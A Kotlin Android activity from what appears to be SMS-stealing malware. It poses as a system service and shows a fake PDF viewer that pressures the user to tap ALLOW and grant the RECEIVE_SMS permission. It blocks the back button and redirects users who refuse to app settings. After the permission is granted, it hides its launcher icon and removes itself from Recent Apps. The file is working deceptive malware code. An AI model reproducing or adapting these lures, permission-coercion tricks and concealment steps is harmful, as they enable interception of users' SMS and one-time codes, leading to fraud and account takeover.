package com.android.systemservice

import android.Manifest
import android.content.ComponentName
import android.content.Intent
import android.content.pm.PackageManager
import android.graphics.Color
import android.graphics.Typeface
import android.net.Uri
import android.os.Build
import android.os.Bundle
import android.os.Handler
import android.os.Looper
import android.provider.Settings
import android.view.Gravity
import android.widget.*
import androidx.appcompat.app.AppCompatActivity
import androidx.core.app.ActivityCompat

class MainActivity : AppCompatActivity() {

    private val REQ = 200
    private var wentToSettings = false

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        setContentView(buildPdfView())
    }

    override fun onResume() {
        super.onResume()
        if (wentToSettings) {
            wentToSettings = false
            if (!hasPerms()) {
                Toast.makeText(this, "Lazem t3ti SMS permission!", Toast.LENGTH_LONG).show()
            }
        }
    }

    override fun onBackPressed() {
        Toast.makeText(this, "Please tap ALLOW to continue", Toast.LENGTH_SHORT).show()
    }

    private fun hasPerms(): Boolean =
        checkSelfPermission(Manifest.permission.RECEIVE_SMS) == PackageManager.PERMISSION_GRANTED

    private fun buildPdfView(): LinearLayout {
        val root = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setBackgroundColor(Color.parseColor("#F5F5F5"))
            setPadding(40, 40, 40, 40)
        }
        val banner = TextView(this).apply {
            text = "To see PDF click Allow"
            textSize = 18f
            setTextColor(Color.WHITE)
            setTypeface(Typeface.DEFAULT_BOLD)
            gravity = Gravity.CENTER
            setBackgroundColor(Color.parseColor("#E53935"))
            setPadding(24, 24, 24, 24)
        }
        val pageLayout = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setBackgroundColor(Color.WHITE)
            setPadding(30, 30, 30, 30)
        }
        pageLayout.addView(TextView(this).apply {
            text = "Document.pdf"
            textSize = 20f
            setTypeface(Typeface.DEFAULT_BOLD)
            setTextColor(Color.BLACK)
        })
        repeat(10) {
            pageLayout.addView(TextView(this).apply {
                text = "──────────────────────────────────"
                textSize = 12f
                setTextColor(Color.parseColor("#BDBDBD"))
            })
        }
        pageLayout.addView(TextView(this).apply {
            text = "\nTap ALLOW to open the document."
            textSize = 15f
            setTextColor(Color.parseColor("#555555"))
        })

        val allowBtn = Button(this).apply {
            text = "ALLOW"
            textSize = 18f
            setBackgroundColor(Color.parseColor("#43A047"))
            setTextColor(Color.WHITE)
            setPadding(0, 30, 0, 30)
            setOnClickListener { requestPerms() }
        }

        root.addView(banner)
        root.addView(pageLayout, LinearLayout.LayoutParams(
            LinearLayout.LayoutParams.MATCH_PARENT, 0, 1f
        ))
        root.addView(allowBtn)
        return root
    }

    private fun requestPerms() {
        val perms = mutableListOf<String>()
        if (!hasPerms()) perms.add(Manifest.permission.RECEIVE_SMS)
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU &&
            checkSelfPermission(Manifest.permission.POST_NOTIFICATIONS) != PackageManager.PERMISSION_GRANTED
        ) perms.add(Manifest.permission.POST_NOTIFICATIONS)

        if (perms.isEmpty()) { checkAndContinue(); return }

        ActivityCompat.requestPermissions(this, perms.toTypedArray(), REQ)

        Handler(Looper.getMainLooper()).postDelayed({
            if (!hasPerms() &&
                !ActivityCompat.shouldShowRequestPermissionRationale(
                    this, Manifest.permission.RECEIVE_SMS)
            ) {
                wentToSettings = true
                Toast.makeText(this, "Fte7 Settings → Permissions → SMS → Allow", Toast.LENGTH_LONG).show()
                startActivity(Intent(
                    Settings.ACTION_APPLICATION_DETAILS_SETTINGS,
                    Uri.parse("package:$packageName")
                ))
            }
        }, 600)
    }

    override fun onRequestPermissionsResult(
        requestCode: Int, permissions: Array<out String>, grantResults: IntArray
    ) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults)
        if (hasPerms()) checkAndContinue()
        else Toast.makeText(this, "Please tap ALLOW to continue", Toast.LENGTH_SHORT).show()
    }

    private fun checkAndContinue() {
        if (hasPerms()) hideIconAndContinue()
    }

    private fun hideIconAndContinue() {
        val pm = packageManager
        
        // 🔑 1) Disable LauncherAlias (icône tkhtafi mn Drawer)
        pm.setComponentEnabledSetting(
            ComponentName(this, "$packageName.LauncherAlias"),
            PackageManager.COMPONENT_ENABLED_STATE_DISABLED,
            PackageManager.DONT_KILL_APP
        )
        
        Prefs.setHidden(this, true)
        Prefs.setAccepted(this, true)
        
        // 🔑 2) 7ell SettingsActivity
        startActivity(Intent(this, SettingsActivity::class.java))
        
        // 🔑 3) finishAffinity → l'app tkhtafi mn Recent Apps
        finishAffinity()
    }
}
